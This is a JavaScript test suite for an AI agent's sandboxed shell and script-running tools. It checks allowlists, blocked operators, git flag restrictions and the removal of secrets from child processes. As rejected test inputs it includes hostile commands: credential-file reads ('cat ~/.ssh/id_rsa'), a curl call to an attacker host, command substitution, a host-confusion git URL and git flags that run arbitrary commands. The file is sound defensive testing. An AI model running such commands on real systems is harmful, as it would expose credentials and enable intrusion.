// tests/mcp/tools/shell.test.js
//
// Zero real disk access and zero real subprocesses. Strategy:
//   • In-memory fs (installMemfs) so existsSync / path checks operate on an
//     in-RAM map — no temp scripts are ever written to the machine.
//   • Mock child_process.spawn (same approach as validateWrittenFile.test.js)
//     to return a fake child that emits configurable stdout/stderr + exit code,
//     so the handlers' validation, output formatting, and exit handling are
//     exercised without launching node/python3/sh.
//
// IMPORTANT: install the fs + spawn mocks BEFORE importing paths.js / shell.js.
// Node creates a builtin module's ESM facade (snapshotting its named exports) on
// the first `import from "<builtin>"`; patching first makes the named imports in
// shell.js bind to our mocks.

import "#require-box";
import { describe, test, after, beforeEach, afterEach } from "node:test";
import assert from "node:assert/strict";
import { EventEmitter } from "node:events";
import { PassThrough } from "node:stream";
import { resolve, join } from "node:path";
import { createRequire } from "node:module";
import { installMemfs } from "../../../helpers/memfs.js";

const mem = installMemfs({ root: "/mem/shell" });

// ─── Mocked spawn ─────────────────────────────────────────────────────────────
const require = createRequire(import.meta.url);
const cp = require("child_process");

function createMockChild({ exitCode = 0, stdout = "", stderr = "" } = {}) {
  const child = new EventEmitter();
  child.stdin = new PassThrough();
  child.stdout = new PassThrough();
  child.stderr = new PassThrough();
  child.kill = () => {};
  process.nextTick(() => {
    if (stdout) child.stdout.end(Buffer.from(stdout));
    else child.stdout.end();
    if (stderr) child.stderr.end(Buffer.from(stderr));
    else child.stderr.end();
    child.emit("close", exitCode);
  });
  return child;
}

let _spawnImpl = () => createMockChild({ exitCode: 0 });
let spawnCalls = [];
const { mock } = await import("node:test");
mock.method(cp, "spawn", (...args) => {
  spawnCalls.push(args);
  return _spawnImpl(...args);
});

// ─── Setup: register the in-memory root as allowed, enable shell ─────────────
const { setAllowlist } = await import("../../../../lib/routes/paths.js");
await setAllowlist([mem.root]);
process.env.APERIO_ENABLE_SHELL = "1";
process.env.APERIO_SANDBOX = "off";

const shell = await import("../../../../mcp/tools/shell.js");
const { GITHUB_AUTH_FLAG } = await import("../../../../mcp/tools/shell/command.js");

after(() => mem.restore());

// Temp helpers (in-memory)
function tmpPath(name) { return join(mem.root, name); }
function writeTmp(name, content) { return mem.writeFile(tmpPath(name), content); }

// =============================================================================
// runNodeScriptHandler
// =============================================================================

describe("runNodeScriptHandler", () => {
  const script = writeTmp("test.js", "console.log('hello from node');\n");

  test("rejects non-.js file", async () => {
    const r = await shell.runNodeScriptHandler({ script: "/nonexistent/script.py" });
    assert.ok(r.content[0].text.includes(".js"));
  });

  test("rejects path outside write allowlist", async () => {
    const r = await shell.runNodeScriptHandler({ script: "/etc/passwd.js" });
    assert.ok(r.content[0].text.includes("not allowed"));
  });

  test("rejects missing script", async () => {
    const r = await shell.runNodeScriptHandler({ script: tmpPath("ghost.js") });
    assert.ok(r.content[0].text.includes("not found"));
    assert.match(r.content[0].text, /write_file with this exact path/i);
  });

  test("does not tell the model to create a missing bundled skill helper", async () => {
    const missingHelper = join(process.cwd(), "skills", "pptx", "scripts", "generate.js");
    const r = await shell.runNodeScriptHandler({ script: missingHelper });
    assert.match(r.content[0].text, /bundled skill helper not found/i);
    assert.match(r.content[0].text, /session workspace/i);
    assert.match(r.content[0].text, /do not create or overwrite files under [`']?skills\//i);
    assert.doesNotMatch(r.content[0].text, /write_file with this exact path/i);
  });

  test("executes and returns output", async () => {
    _spawnImpl = () => createMockChild({ exitCode: 0, stdout: "hello from node" });
    const r = await shell.runNodeScriptHandler({ script, args: ["hello"] });
    assert.ok(r.content[0].text.includes("✅ Exit 0"));
    assert.ok(r.content[0].text.includes("hello from node"));
  });

  test("recovers CLI-style verifier args accidentally folded into script", async () => {
    spawnCalls = [];
    _spawnImpl = () => createMockChild({ exitCode: 0, stdout: "verified" });
    const output = tmpPath("aperio-title.pptx");
    const r = await shell.runNodeScriptHandler({ script: `${script} ${output}` });
    assert.ok(r.content[0].text.includes("✅ Exit 0"));
    assert.deepEqual(spawnCalls.at(-1)[1].slice(1), [output]);
  });

  // Regression: session 0cef2a8c passed a project-looking relative path while
  // the helper already ran with the session workspace as cwd. Without repair,
  // verify.js looked under <session>/var/scratch/... instead of beside the deck.
  test("rebases var/scratch artifact args onto the active script workspace", async () => {
    spawnCalls = [];
    _spawnImpl = () => createMockChild({ exitCode: 0, stdout: "verified" });
    const output = writeTmp("aperio-bullets.pptx", "pptx bytes");
    const r = await shell.runNodeScriptHandler({
      script,
      args: ["var/scratch/aperio-bullets.pptx"],
    });
    assert.ok(r.content[0].text.includes("✅ Exit 0"));
    assert.deepEqual(spawnCalls.at(-1)[1].slice(1), [resolve(output)]);
  });

  // Regression: a script called pdf-lib's doc.save(name) — which returns
  // bytes and never touches disk — then logged "Successfully created" anyway.
  // Exit 0 + confident stdout is not proof the file exists; the response text
  // should flag the mismatch instead of letting the model repeat the claim.
  test("warns when stdout claims a file that was never actually written", async () => {
    _spawnImpl = () => createMockChild({ exitCode: 0, stdout: "Successfully created aperio-title.pdf" });
    const r = await shell.runNodeScriptHandler({ script });
    assert.ok(r.content[0].text.includes("✅ Exit 0"));
    assert.match(r.content[0].text, /stdout claims .*aperio-title\.pdf.* was created, but no such file exists/i);
  });

  test("does not warn when the claimed file actually exists in cwd", async () => {
    writeTmp("real-output.pdf", "%PDF-1.7 fake bytes");
    _spawnImpl = () => createMockChild({ exitCode: 0, stdout: "Successfully created real-output.pdf" });
    const r = await shell.runNodeScriptHandler({ script });
    assert.ok(r.content[0].text.includes("✅ Exit 0"));
    assert.doesNotMatch(r.content[0].text, /stdout claims/i);
  });

  test("does not warn on stdout with no creation claim", async () => {
    _spawnImpl = () => createMockChild({ exitCode: 0, stdout: "reading config.json for options" });
    const r = await shell.runNodeScriptHandler({ script });
    assert.ok(r.content[0].text.includes("✅ Exit 0"));
    assert.doesNotMatch(r.content[0].text, /stdout claims/i);
  });

  test("does not run the artifact check on a non-zero exit", async () => {
    _spawnImpl = () => createMockChild({ exitCode: 1, stdout: "Successfully created never-happened.pdf" });
    const r = await shell.runNodeScriptHandler({ script });
    assert.ok(r.content[0].text.includes("❌ Exit 1"));
    assert.doesNotMatch(r.content[0].text, /stdout claims/i);
  });
});

// =============================================================================
// runPythonScriptHandler
// =============================================================================

describe("runPythonScriptHandler", () => {
  const script = writeTmp("test.py", "print('hello from python')\n");

  test("rejects non-.py file", async () => {
    const r = await shell.runPythonScriptHandler({ script: "/nonexistent/script.js" });
    assert.ok(r.content[0].text.includes(".py"));
  });

  test("rejects path outside write allowlist", async () => {
    const r = await shell.runPythonScriptHandler({ script: "/etc/passwd.py" });
    assert.ok(r.content[0].text.includes("not allowed"));
  });

  test("rejects missing script", async () => {
    const r = await shell.runPythonScriptHandler({ script: tmpPath("ghost.py") });
    assert.ok(r.content[0].text.includes("not found"));
  });

  test("executes and returns output", async () => {
    _spawnImpl = () => createMockChild({ exitCode: 0, stdout: "hello from python" });
    const r = await shell.runPythonScriptHandler({ script });
    assert.ok(r.content[0].text.includes("✅ Exit 0"));
    assert.ok(r.content[0].text.includes("hello from python"));
  });
});

// =============================================================================
// runShellHandler
// =============================================================================

describe("runShellHandler", () => {
  test("rejects empty command", async () => {
    const r = await shell.runShellHandler({ command: "" });
    assert.ok(r.content[0].text.includes("No command"));
  });

  test("rejects banned operator", async () => {
    const r = await shell.runShellHandler({ command: "ls; rm" });
    assert.ok(r.content[0].text.includes("Shell operator"));
  });

  test("rejects disallowed command", async () => {
    const r = await shell.runShellHandler({ command: "sudo rm" });
    assert.ok(r.content[0].text.includes("Command not allowed"));
  });

  test("accepts a quoted program name without invoking a shell", async () => {
    _spawnImpl = () => createMockChild({ exitCode: 0 });
    const r = await shell.runShellHandler({ command: "'node' --version", cwd: mem.root });
    assert.ok(r.content[0].text.includes("✅ Exit 0"), r.content[0].text);
  });

  test("rejects empty pipe segment", async () => {
    const r = await shell.runShellHandler({ command: "ls || rm" });
    assert.ok(r.content[0].text.includes("Empty command segment"));
  });

  test("rejects disallowed cwd", async () => {
    const r = await shell.runShellHandler({ command: "ls", cwd: "/etc" });
    assert.match(r.content[0].text, /Working folder not allowed: .*etc/);
    assert.match(r.content[0].text, /Leave cwd empty/);
    assert.ok(r.content[0].text.includes("not allowed"));
  });

  test("executes allowed command", async () => {
    spawnCalls = [];
    _spawnImpl = () => createMockChild({ exitCode: 0, stdout: "v26.0.0" });
    const r = await shell.runShellHandler({ command: "node --version", cwd: mem.root });
    assert.ok(r.content[0].text.includes("✅ Exit 0"), r.content[0].text);
    assert.equal(spawnCalls[0][0], "node");
    assert.deepEqual(spawnCalls[0][1], ["--version"]);
    assert.equal(spawnCalls[0][2].shell, undefined, "must never invoke a shell");
  });

  test("allows wc in a pipe", async () => {
    _spawnImpl = () => createMockChild({ exitCode: 0, stdout: "0" });
    const r = await shell.runShellHandler({ command: "ls | wc -l", cwd: mem.root });
    assert.ok(r.content[0].text.includes("✅ Exit 0"), r.content[0].text);
  });

  test("rejects a literal-newline command injection before spawning", async () => {
    spawnCalls = [];
    const r = await shell.runShellHandler({ command: "ls\nsudo rm", cwd: mem.root });
    assert.match(r.content[0].text, /Newlines/);
    assert.equal(spawnCalls.length, 0);
  });

  test("rejects command substitution inside double quotes", async () => {
    spawnCalls = [];
    const r = await shell.runShellHandler({ command: 'ls "$(node evil.js)"', cwd: mem.root });
    assert.match(r.content[0].text, /operator "\$\("/);
    assert.equal(spawnCalls.length, 0);
  });

  test("rejects backticks inside double quotes", async () => {
    spawnCalls = [];
    const r = await shell.runShellHandler({ command: 'ls "`node evil.js`"', cwd: mem.root });
    assert.match(r.content[0].text, /operator "`"/);
    assert.equal(spawnCalls.length, 0);
  });

  test("redirect attempt gives write_file guidance for the screenshot workflow", async () => {
    spawnCalls = [];
    const r = await shell.runShellHandler({ command: 'echo "const x = 1" > import.js', cwd: mem.root });
    assert.match(r.content[0].text, /write_file/);
    assert.equal(spawnCalls.length, 0);
  });

  test("executes structured steps sequentially", async () => {
    spawnCalls = [];
    _spawnImpl = (program) => createMockChild({ exitCode: 0, stdout: program });
    const r = await shell.runShellHandler({
      steps: [
        { program: "node", args: ["--version"] },
        { program: "npm", args: ["test"] },
      ],
      cwd: mem.root,
    });
    assert.deepEqual(spawnCalls.map(call => call[0]), ["node", "npm"]);
    assert.match(r.content[0].text, /Step 1\/2/);
    assert.match(r.content[0].text, /Step 2\/2/);
  });

  test("structured steps stop after the first failure by default", async () => {
    spawnCalls = [];
    _spawnImpl = (program) => createMockChild({ exitCode: program === "node" ? 1 : 0 });
    await shell.runShellHandler({
      steps: [
        { program: "node", args: ["build.js"] },
        { program: "npm", args: ["test"] },
      ],
      cwd: mem.root,
    });
    assert.deepEqual(spawnCalls.map(call => call[0]), ["node"]);
  });

  test("validates every structured step before executing any", async () => {
    spawnCalls = [];
    const r = await shell.runShellHandler({
      steps: [
        { program: "node", args: ["--version"] },
        { program: "sudo", args: ["rm"] },
      ],
      cwd: mem.root,
    });
    assert.match(r.content[0].text, /Command not allowed/);
    assert.equal(spawnCalls.length, 0);
  });
});

// =============================================================================
// runShellHandler — SHELL-01 argument boundary
// =============================================================================

describe("runShellHandler SHELL-01 boundary", () => {
  const ok = () => { _spawnImpl = () => createMockChild({ exitCode: 0, stdout: "ok" }); };

  // ── Rejected: the documented bypasses ──────────────────────────────────────
  test("rejects node inline eval (-e)", async () => {
    const r = await shell.runShellHandler({ command: 'node -e "process.exit(0)"', cwd: mem.root });
    assert.ok(r.content[0].text.includes("inline-code flag"), r.content[0].text);
  });

  test("rejects node combined -pe", async () => {
    const r = await shell.runShellHandler({ command: 'node -pe "1+1"', cwd: mem.root });
    assert.ok(r.content[0].text.includes("inline-code flag"), r.content[0].text);
  });

  test("rejects python3 inline eval (-c)", async () => {
    const r = await shell.runShellHandler({ command: 'python3 -c "import os"', cwd: mem.root });
    assert.ok(r.content[0].text.includes("inline-code flag"), r.content[0].text);
  });

  test("rejects find -exec", async () => {
    const r = await shell.runShellHandler({ command: "find . -type f -exec rm {} +", cwd: mem.root });
    assert.ok(r.content[0].text.includes('find "-exec"'), r.content[0].text);
  });

  test("rejects git -c config override", async () => {
    const r = await shell.runShellHandler({ command: "git -c core.pager=evil log", cwd: mem.root });
    assert.ok(r.content[0].text.includes('git "-c"'), r.content[0].text);
  });

  test("rejects git push to a named remote (network destination)", async () => {
    const r = await shell.runShellHandler({ command: "git push origin main", cwd: mem.root });
    assert.ok(r.content[0].text.includes("must be a local filesystem path"), r.content[0].text);
  });

  test("rejects git push to github.com when GITHUB_TOKEN is not configured", async () => {
    const r = await shell.runShellHandler({ command: "git push https://github.com/x/y.git main", cwd: mem.root });
    assert.ok(r.content[0].text.includes("needs GITHUB_TOKEN"), r.content[0].text);
  });

  test("rejects git push to a non-github URL remote", async () => {
    const r = await shell.runShellHandler({ command: "git push https://gitlab.com/x/y.git main", cwd: mem.root });
    assert.ok(r.content[0].text.includes("must be a local filesystem path"), r.content[0].text);
  });

  test("rejects git clone from an ssh remote", async () => {
    const r = await shell.runShellHandler({ command: "git clone git@github.com:x/y.git", cwd: mem.root });
    assert.ok(r.content[0].text.includes("must be a local filesystem path"), r.content[0].text);
  });

  test("rejects cat of a file outside the allowlist", async () => {
    const r = await shell.runShellHandler({ command: "cat /etc/passwd", cwd: mem.root });
    assert.ok(r.content[0].text.includes("not in an allowed read path"), r.content[0].text);
  });

  test("rejects reading a tilde path outside the allowlist", async () => {
    const r = await shell.runShellHandler({ command: "cat ~/.ssh/id_rsa", cwd: mem.root });
    assert.ok(r.content[0].text.includes("not in an allowed read path"), r.content[0].text);
  });

  test("rejects node script outside the allowlist", async () => {
    const r = await shell.runShellHandler({ command: "node /tmp/evil.js", cwd: mem.root });
    assert.ok(r.content[0].text.includes("not in an allowed path"), r.content[0].text);
  });

  test("curl is no longer allowlisted", async () => {
    const r = await shell.runShellHandler({ command: "curl http://attacker.tld", cwd: mem.root });
    assert.ok(r.content[0].text.includes("Command not allowed"), r.content[0].text);
  });

  // ── Still permitted: the legitimate workflows ──────────────────────────────
  test("allows running a script file inside the allowlist", async () => {
    ok();
    const r = await shell.runShellHandler({ command: `node ${join(mem.root, "script.js")}`, cwd: mem.root });
    assert.ok(r.content[0].text.includes("✅ Exit 0"), r.content[0].text);
  });

  test("allows grep of a file inside the allowlist", async () => {
    ok();
    const r = await shell.runShellHandler({ command: `grep foo ${join(mem.root, "file.txt")}`, cwd: mem.root });
    assert.ok(r.content[0].text.includes("✅ Exit 0"), r.content[0].text);
  });

  test("allows a read-only git subcommand", async () => {
    ok();
    const r = await shell.runShellHandler({ command: "git log --oneline", cwd: mem.root });
    assert.ok(r.content[0].text.includes("✅ Exit 0"), r.content[0].text);
  });

  test("allows git add and commit (cwd-scoped, no remote)", async () => {
    ok();
    const r1 = await shell.runShellHandler({ command: "git add file.txt", cwd: mem.root });
    assert.ok(r1.content[0].text.includes("✅ Exit 0"), r1.content[0].text);
    const r2 = await shell.runShellHandler({ command: 'git commit -m "test"', cwd: mem.root });
    assert.ok(r2.content[0].text.includes("✅ Exit 0"), r2.content[0].text);
  });

  test("allows git init/push/clone against a local path, inside allowed paths", async () => {
    ok();
    const r1 = await shell.runShellHandler({ command: `mkdir -p ${join(mem.root, "remote.git")}`, cwd: mem.root });
    assert.ok(r1.content[0].text.includes("✅ Exit 0"), r1.content[0].text);
    const r2 = await shell.runShellHandler({ command: `git init --bare ${join(mem.root, "remote.git")}`, cwd: mem.root });
    assert.ok(r2.content[0].text.includes("✅ Exit 0"), r2.content[0].text);
    const r3 = await shell.runShellHandler({ command: `git push ${join(mem.root, "remote.git")} main`, cwd: mem.root });
    assert.ok(r3.content[0].text.includes("✅ Exit 0"), r3.content[0].text);
  });

  describe("git push/clone to github.com (gated on GITHUB_TOKEN alone)", () => {
    const ENV_KEYS = ["GITHUB_TOKEN"];
    let saved;
    beforeEach(() => { saved = Object.fromEntries(ENV_KEYS.map(k => [k, process.env[k]])); });
    afterEach(() => { for (const k of ENV_KEYS) saved[k] === undefined ? delete process.env[k] : process.env[k] = saved[k]; });

    test("rejects a github.com URL with embedded credentials, even with a token configured", async () => {
      process.env.GITHUB_TOKEN = "secret-token";
      const r = await shell.runShellHandler({ command: "git push https://x:y@github.com/o/r.git main", cwd: mem.root });
      assert.ok(r.content[0].text.includes("not a valid bare GitHub URL"), r.content[0].text);
    });

    test("rejects a host-confusion URL (github.com as userinfo, not host)", async () => {
      process.env.GITHUB_TOKEN = "secret-token";
      const r = await shell.runShellHandler({ command: "git push https://github.com@evil.tld/o/r.git main", cwd: mem.root });
      // real hostname is evil.tld, not github.com — must not be treated as a github remote
      assert.ok(r.content[0].text.includes("must be a local filesystem path"), r.content[0].text);
    });

    test("rejects github.com push when no token is configured", async () => {
      delete process.env.GITHUB_TOKEN;
      const r = await shell.runShellHandler({ command: "git push https://github.com/o/r.git main", cwd: mem.root });
      assert.ok(r.content[0].text.includes("needs GITHUB_TOKEN"), r.content[0].text);
    });

    test("keeps the token out of argv, and redacts both of its forms from output", async () => {
      process.env.GITHUB_TOKEN = "secret-token";
      spawnCalls = [];
      _spawnImpl = () => createMockChild({ exitCode: 0, stdout: `pushed to https://x-access-token:secret-token@github.com/o/r.git ${btoa("x-access-token:secret-token")}` });
      const r = await shell.runShellHandler({ command: "git push https://github.com/o/r.git main", cwd: mem.root });
      assert.ok(r.content[0].text.includes("✅ Exit 0"), r.content[0].text);
      assert.ok(!r.content[0].text.includes("secret-token"), r.content[0].text);
      assert.equal(r.content[0].text.split("[REDACTED]").length, 3, r.content[0].text);
      const [, args, { env }] = spawnCalls.at(-1);
      assert.ok(args.includes("https://github.com/o/r.git"), args.join(" "));
      assert.ok(!args.join(" ").includes("secret-token"), args.join(" "));
      assert.equal(env.APERIO_GITHUB_AUTH, `Authorization: Basic ${btoa("x-access-token:secret-token")}`);
    });

    test("git clone passes a bare URL, so git cannot save the token", async () => {
      process.env.GITHUB_TOKEN = "secret-token";
      spawnCalls = [];
      _spawnImpl = () => createMockChild({ exitCode: 0 });
      await shell.runShellHandler({ command: `git clone --depth 1 https://github.com/o/r.git ${join(mem.root, "r")}`, cwd: mem.root });
      const [file, args] = spawnCalls.at(-1);
      assert.equal(file, "git");
      assert.deepEqual(args, [GITHUB_AUTH_FLAG, "clone", "--template=", "--depth", "1", "https://github.com/o/r.git", join(mem.root, "r")]);
    });
  });

  describe("git init and clone run outside the sandbox with fixed options", () => {
    const run = (command) => shell.runShellHandler({ command, cwd: mem.root });

    test("git init with a branch name runs with no hook templates and no user config", async () => {
      ok();
      spawnCalls = [];
      const r = await run(`git init -b main ${join(mem.root, "made")}`);
      assert.ok(r.content[0].text.includes("✅ Exit 0"), r.content[0].text);
      const [file, args, opts] = spawnCalls.at(-1);
      assert.equal(file, "git");
      assert.deepEqual(args, ["init", "--template=", "-b", "main", join(mem.root, "made")]);
      assert.equal(opts.env.GIT_CONFIG_NOSYSTEM, "1");
      assert.ok(opts.env.GIT_CONFIG_GLOBAL);
    });

    test("git clone of a local path with -b runs the same way", async () => {
      ok();
      spawnCalls = [];
      const r = await run(`git clone -b main ${join(mem.root, "remote.git")} ${join(mem.root, "copy")}`);
      assert.ok(r.content[0].text.includes("✅ Exit 0"), r.content[0].text);
      assert.deepEqual(spawnCalls.at(-1)[1].slice(0, 2), ["clone", "--template="]);
    });

    for (const [name, command, expected] of [
      ["a template folder", "git init --template=/tmp/evil x", /not allowed/],
      ["a separate git dir", "git init --separate-git-dir=/tmp/x y", /not allowed/],
      ["options before init", "git --git-dir=/tmp/x init", /options before "init"/],
      ["two folders for init", "git init a b", /one folder/],
      ["clone --upload-pack", "git clone --upload-pack=touch /mem/shell/remote.git c", /execute arbitrary commands/],
      ["clone -u", "git clone -u touch /mem/shell/remote.git c", /not allowed/],
      ["clone --config", "git clone --config core.fsmonitor=x /mem/shell/remote.git c", /execute arbitrary commands/],
      ["fetch --upload-pack", "git fetch --upload-pack=touch /mem/shell/remote.git", /execute arbitrary commands/],
      ["push --receive-pack", "git push --receive-pack=touch /mem/shell/remote.git main", /execute arbitrary commands/],
      ["push --exec", "git push --exec=touch /mem/shell/remote.git main", /execute arbitrary commands/],
    ]) {
      test(`rejects ${name}`, async () => {
        ok();
        spawnCalls = [];
        const r = await run(command);
        assert.match(r.content[0].text, expected);
        assert.equal(spawnCalls.length, 0);
      });
    }
  });

  test("allows the skill workflow: node script piped to a quoted grep pattern", async () => {
    ok();
    const r = await shell.runShellHandler({
      command: `node ${join(mem.root, "read.js")} out.pptx | grep -iE "lorem|ipsum" out.pptx`,
      cwd: mem.root,
    });
    assert.ok(r.content[0].text.includes("✅ Exit 0"), r.content[0].text);
  });

  test("allows node --version (no script arg, no eval)", async () => {
    ok();
    const r = await shell.runShellHandler({ command: "node --version", cwd: mem.root });
    assert.ok(r.content[0].text.includes("✅ Exit 0"), r.content[0].text);
  });
});

// =============================================================================
// makeTailBiasedSink (#3 — tail-biased output cap)
// =============================================================================

describe("makeTailBiasedSink", () => {
  test("returns the whole stream untouched when it fits", () => {
    const s = shell.makeTailBiasedSink(10, 20);
    s.push(Buffer.from("hello world")); // 11 bytes <= 30
    assert.equal(s.toString(), "hello world");
    assert.equal(s.bytes, 11);
  });

  test("keeps head + tail and drops the middle once over cap", () => {
    const s = shell.makeTailBiasedSink(8, 12); // cap = 20
    s.push(Buffer.from("HEADHEAD" + "x".repeat(100) + "TAILTAILTAIL"));
    const out = s.toString();
    assert.match(out, /^HEADHEAD/, "keeps the head");
    assert.match(out, /TAILTAILTAIL$/, "keeps the tail verdict");
    assert.match(out, /omitted to fit context/, "marks the omission");
    assert.ok(!out.includes("x".repeat(50)), "drops the middle");
    assert.equal(s.bytes, 8 + 100 + 12);
  });

  test("tail survives across many small chunks with bounded memory", () => {
    const s = shell.makeTailBiasedSink(8, 12);
    for (let i = 0; i < 1000; i++) s.push(Buffer.from("ab"));
    s.push(Buffer.from("VERDICT_END!"));
    const out = s.toString();
    assert.match(out, /^abababab/, "head is the first bytes seen");
    assert.match(out, /VERDICT_END!$/, "tail is the last bytes seen");
    assert.match(out, /omitted to fit context/);
  });

  test("a single oversized chunk is still tail-trimmed", () => {
    const s = shell.makeTailBiasedSink(4, 6);
    s.push(Buffer.from("HEAD" + "z".repeat(1000) + "ENDEND"));
    const out = s.toString();
    assert.match(out, /^HEAD/);
    assert.match(out, /ENDEND$/);
  });

  test("a cap set after import sizes the default sink and the truncation note", async () => {
    const saved = process.env.APERIO_SHELL_MAX_OUTPUT_BYTES;
    process.env.APERIO_SHELL_MAX_OUTPUT_BYTES = "2048";
    try {
      const s = shell.makeTailBiasedSink();
      s.push(Buffer.from("y".repeat(4096)));
      assert.match(s.toString(), /omitted to fit context/);

      _spawnImpl = () => createMockChild({ exitCode: 0, stdout: "z".repeat(4096) });
      const r = await shell.runShellHandler({ command: "node build.js", cwd: mem.root });
      assert.match(r.content[0].text, /stdout truncated \(4KB > 2KB\)/);
    } finally {
      if (saved === undefined) delete process.env.APERIO_SHELL_MAX_OUTPUT_BYTES;
      else process.env.APERIO_SHELL_MAX_OUTPUT_BYTES = saved;
    }
  });
});

// =============================================================================
// runShellHandler output capping (#3 — verdict at the tail survives)
// =============================================================================

describe("runShellHandler shell switch", () => {
  test("a switch turned off after import refuses to run", async () => {
    const saved = process.env.APERIO_ENABLE_SHELL;
    let spawned = false;
    _spawnImpl = () => { spawned = true; return createMockChild({ exitCode: 0, stdout: "ran" }); };
    process.env.APERIO_ENABLE_SHELL = "0";
    try {
      const r = await shell.runShellHandler({ command: "node build.js", cwd: mem.root });
      assert.match(r.content[0].text, /run_shell is disabled/);
      assert.equal(spawned, false);
    } finally {
      process.env.APERIO_ENABLE_SHELL = saved;
    }
  });
});

describe("runShellHandler tail-biased output", () => {
  test("keeps the tail verdict when stdout exceeds the cap", async () => {
    const big = "BUILD_START\n" + "noise\n".repeat(60000) + "BUILD FAILED: 3 errors\n";
    _spawnImpl = () => createMockChild({ exitCode: 1, stdout: big });
    const r = await shell.runShellHandler({ command: "node build.js", cwd: mem.root });
    const text = r.content[0].text;
    assert.match(text, /BUILD_START/, "head retained");
    assert.match(text, /BUILD FAILED: 3 errors/, "tail verdict reaches the model");
    assert.match(text, /omitted to fit context/, "omission marked");
  });
});

// =============================================================================
// syntaxCheckHandler
// =============================================================================

describe("syntaxCheckHandler", () => {
  const goodScript = writeTmp("good.js", "const x = 42;\nmodule.exports = x;\n");
  const badScript  = writeTmp("bad.js", "const x = ;\n");

  test("rejects non-JS file", async () => {
    const r = await shell.syntaxCheckHandler({ path: "/nonexistent/file.py" });
    assert.ok(r.content[0].text.includes(".js"));
  });

  test("rejects disallowed read path", async () => {
    const r = await shell.syntaxCheckHandler({ path: "/nonexistent/no-access-file.js" });
    assert.ok(r.content[0].text.includes("not in allowed read path"), `Got: ${r.content[0].text}`);
  });

  test("rejects missing file", async () => {
    const r = await shell.syntaxCheckHandler({ path: tmpPath("ghost.js") });
    assert.ok(r.content[0].text.includes("not found"));
  });

  test("valid syntax", async () => {
    _spawnImpl = () => createMockChild({ exitCode: 0 });
    const r = await shell.syntaxCheckHandler({ path: goodScript });
    assert.ok(r.content[0].text.includes("✅ Syntax OK"));
  });

  test("invalid syntax", async () => {
    _spawnImpl = () => createMockChild({ exitCode: 1, stderr: "SyntaxError: Unexpected token ';'" });
    const r = await shell.syntaxCheckHandler({ path: badScript });
    assert.ok(r.content[0].text.includes("❌ Syntax errors"));
  });
});

describe("child process environment", () => {
  const SECRETS = { ANTHROPIC_API_KEY: "sk-ant-int-secret", DEEPSEEK_API_KEY: "ds-int-secret", GITHUB_TOKEN: "gh-int-secret", APERIO_AUTH_TOKEN: "auth-int-secret" };
  let saved;
  beforeEach(() => {
    saved = Object.fromEntries(Object.keys(SECRETS).map(k => [k, process.env[k]]));
    Object.assign(process.env, SECRETS);
    spawnCalls = [];
    _spawnImpl = () => createMockChild({ exitCode: 0, stdout: "ok" });
  });
  afterEach(() => {
    for (const [k, v] of Object.entries(saved)) v === undefined ? delete process.env[k] : process.env[k] = v;
  });

  function assertCleanEnv(call) {
    const env = call[2]?.env;
    assert.ok(env, "spawn must get an explicit env");
    assert.equal(env.PATH, process.env.PATH);
    assert.equal(env.APERIO_AGENT_RUN, "1");
    for (const key of Object.keys(SECRETS)) assert.equal(env[key], undefined, key);
    const values = Object.values(env).join("\n");
    for (const secret of Object.values(SECRETS)) assert.ok(!values.includes(secret), secret);
  }

  test("run_node_script gets no secrets", async () => {
    const script = writeTmp("env-node.js", "console.log(1);\n");
    await shell.runNodeScriptHandler({ script });
    assertCleanEnv(spawnCalls.at(-1));
  });

  test("run_python_script gets no secrets", async () => {
    const script = writeTmp("env-py.py", "print(1)\n");
    await shell.runPythonScriptHandler({ script });
    assertCleanEnv(spawnCalls.at(-1));
  });

  test("run_shell gets no secrets, in every part of a pipe", async () => {
    await shell.runShellHandler({ command: "node --version | wc -l", cwd: mem.root });
    assert.equal(spawnCalls.length, 2);
    for (const call of spawnCalls) assertCleanEnv(call);
  });

  test("syntax_check gets no secrets", async () => {
    const path = writeTmp("env-check.js", "const a = 1;\n");
    await shell.syntaxCheckHandler({ path });
    assertCleanEnv(spawnCalls.at(-1));
  });

  test("only a git command for github.com gets the token, as one login header", async () => {
    await shell.runShellHandler({ command: "git push https://github.com/o/r.git main", cwd: mem.root });
    assertCleanEnv(spawnCalls.at(-1));
    assert.ok(spawnCalls.at(-1)[2].env.APERIO_GITHUB_AUTH);
    await shell.runShellHandler({ command: `git push ${join(mem.root, "remote.git")} main`, cwd: mem.root });
    assert.equal(spawnCalls.at(-1)[2].env.APERIO_GITHUB_AUTH, undefined);
  });
});
